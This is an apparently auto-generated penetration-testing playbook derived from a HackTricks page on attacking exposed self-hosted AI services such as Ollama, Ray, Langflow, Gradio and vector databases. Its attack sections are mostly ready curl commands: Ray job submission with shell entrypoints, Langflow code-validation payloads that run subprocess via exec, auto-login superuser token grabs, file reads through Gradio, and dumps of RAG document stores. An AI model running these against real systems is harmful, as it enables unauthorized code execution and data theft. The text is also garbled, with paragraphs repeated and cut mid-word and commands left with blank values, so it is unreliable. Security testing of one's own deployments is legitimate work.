# Exposed Self-Hosted AI Services

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8223BC94CC0BC368`
> Repository: HackTricks-wiki/hacktricks
> Original path: src/AI/AI-Exposed-Self-Hosted-AI-Services.md
> Source: https://github.com/HackTricks-wiki/hacktricks/blob/fa80fac5c88b43a9f461fcf47f4fe5962178e48e/src/AI/AI-Exposed-Self-Hosted-AI-Services.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Distributed compute frameworks treat code execution as their main feature. The Ray Jobs API on the dashboard port (8265) accepts an entrypoint shell command and runs it on the cluster.[[19]](#references) The Oligo ShadowRay research reports that the Jobs API has no authorization and that the dashboard binds to 0.0.0.0. The matching CVE-2023-48022 is disputed because Ray expects to run only inside a controlled network.[[20]](#references) Ray added optional token authentication (RAY_AUTH_MODE=token) in 2.52.0. Ray 2.59 enables it by default for local clusters started with ray.init(); ray start --head without an available token can still start unauthenticated. Ray documents a broader default-au

## Concept

Distributed compute frameworks treat code execution as their main feature. The Ray Jobs API on the dashboard port (8265) accepts an entrypoint shell command and runs it on the cluster.[[19]](#references) The Oligo ShadowRay research reports that the Jobs API has no authorization and that the dashboard binds to 0.0.0.0. The matching CVE-2023-48022 is disputed because Ray expects to run only inside a controlled network.[[20]](#references) Ray added optional token authentication (RAY_AUTH_MODE=token) in 2.52.0. Ray 2.59 enables it by default for local clusters started with ray.init(); ray start --head without an available token can still start unauthenticated. Ray documents a broader default-au

## Objective

Distributed compute frameworks treat code execution as their main feature. The Ray Jobs API on the dashboard port (8265) accepts an entrypoint shell command and runs it on the cluster.[[19]](#references) The Oligo ShadowRay research reports that the Jobs API has no authorization and that the dashboard binds to 0.0.0.0. The matching CVE-2023-48022 is disputed because Ray expects to run only inside a controlled network.[[20]](#references) Ray added optional token authentication (RAY_AUTH_MODE=token) in 2.52.0. Ray 2.59 enables it by default for local clusters started with ray.init(); ray start --head without an available token can still start unauthenticated. Ray documents a broader default-au

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Unauthenticated inference and model-management APIs
- Job submission APIs
- Code "validation" endpoints that run function definitions
- Auto-login and default superuser token routes

## Tools

curl, python, file, docker, nslookup

## Phases

### analysis: Unauthenticated inference and model-management APIs

Model runners usually expose a single REST API that mixes inference routes with administrative routes. Ollama is a good example. It has no built-in authentication and binds to 127.0.0.1:11434 by default, while OLLAMA_HOST changes the bind address.[[1]](#references)[[15]](#references) The official Docker image sets OLLAMA_HOST=0.0.0.0:11434 inside the container, declares EXPOSE 11434 and has no USER instruction, so the server runs as root in the container.[[16]](#references) EXPOSE does not publi

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/show -d '{"model":""}'
# Outbound fetch to a registry you control: only look for the callback
curl -s http://target:11434/api/pull -d '{"model":"/library/test:latest","insecure":true}'
```

**Expected:** returned without credentials already proves the exposure.

### analysis: Job submission APIs

Distributed compute frameworks treat code execution as their main feature. The Ray Jobs API on the dashboard port (8265) accepts an entrypoint shell command and runs it on the cluster.[[19]](#references) The Oligo ShadowRay research reports that the Jobs API has no authorization and that the dashboard binds to 0.0.0.0. The matching CVE-2023-48022 is disputed because Ray expects to run only inside a controlled network.[[20]](#references) Ray added optional token authentication (RAY_AUTH_MODE=toke

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/   # existing entrypoints often contain secrets
# Only if the scope allows code execution: DNS callback as proof
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"nslookup ","runtime_env":{}}'
```

### analysis: Code "validation" endpoints that run function definitions

Agent builders that accept custom Python components sometimes "validate" the code by parsing it with ast and running only the function definitions with exec(). This is not safe. Python evaluates decorators and default argument values when it defines the function, so code placed there runs even if the function body never does. Langflow's POST /api/v1/validate/code worked this way, and was unauthenticated before 1.3.0 (CVE-2025-3248). Raising an exception that contains the command output makes the

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n  pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n  pass"}'
```

**Expected:** output makes the endpoint return the output in the response:[[22]](#references) Test any endpoint that compiles, lints or "checks" user code for this pattern, and prefer a DNS callback as the proof.

### analysis: Auto-login and default superuser token routes

Single-user tools often ship a shortcut that logs every visitor in as the administrator. In Langflow, when AUTO_LOGIN is enabled, GET /api/v1/auto_login returns tokens for the default superuser to any caller. When it is disabled, the route answers Auto login is disabled..[[23]](#references) Langflow OSS 1.0.0 to 1.10.0 enabled it by default (CVE-2026-9103). Chaining it with the authenticated code-validation route above restores unauthenticated RCE (CVE-2026-9198, reported by Harish Kolla).[[24]]

```bash
TOKEN=<REDACTED_SECRET> -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

**Expected:** returns tokens for the default superuser to any caller.

### analysis: File-serving and RPC routes in ML demo UIs

ML demo frameworks serve uploaded and generated files through a generic route and let the frontend call server-side component helpers. Gradio exposes /config, /upload and /file= for this.[[5]](#references) Two patterns are worth testing on any similar framework: Traversal from an upload subdirectory: if the file route only checks that the path starts inside the temp folder, upload a file to create a subdirectory, then climb out of it with ../ or %2e%2e%2f. Gradio 4.0 to 4.10 (CVE-2023-51449) was

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
  -d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file='
```

### analysis: Vector databases used by RAG

RAG stores chunks of the original documents, their embeddings and metadata in a vector database, and the assistant places the top results in its prompt. Read access therefore leaks the plain text of private documents. Write access lets an attacker insert chunks that are later retrieved into other users' prompts, which is persistent indirect prompt injection (see AI Prompts). For self-hosted vector databases, check whether authentication is configured or anonymous access is enabled: Qdrant: self-

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections//points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

## Source

- Repository: `HackTricks-wiki/hacktricks`
- Path: `src/AI/AI-Exposed-Self-Hosted-AI-Services.md`
- Commit: `fa80fac5c88b43a9f461fcf47f4fe5962178e48e`
- URL: https://github.com/HackTricks-wiki/hacktricks/blob/fa80fac5c88b43a9f461fcf47f4fe5962178e48e/src/AI/AI-Exposed-Self-Hosted-AI-Services.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
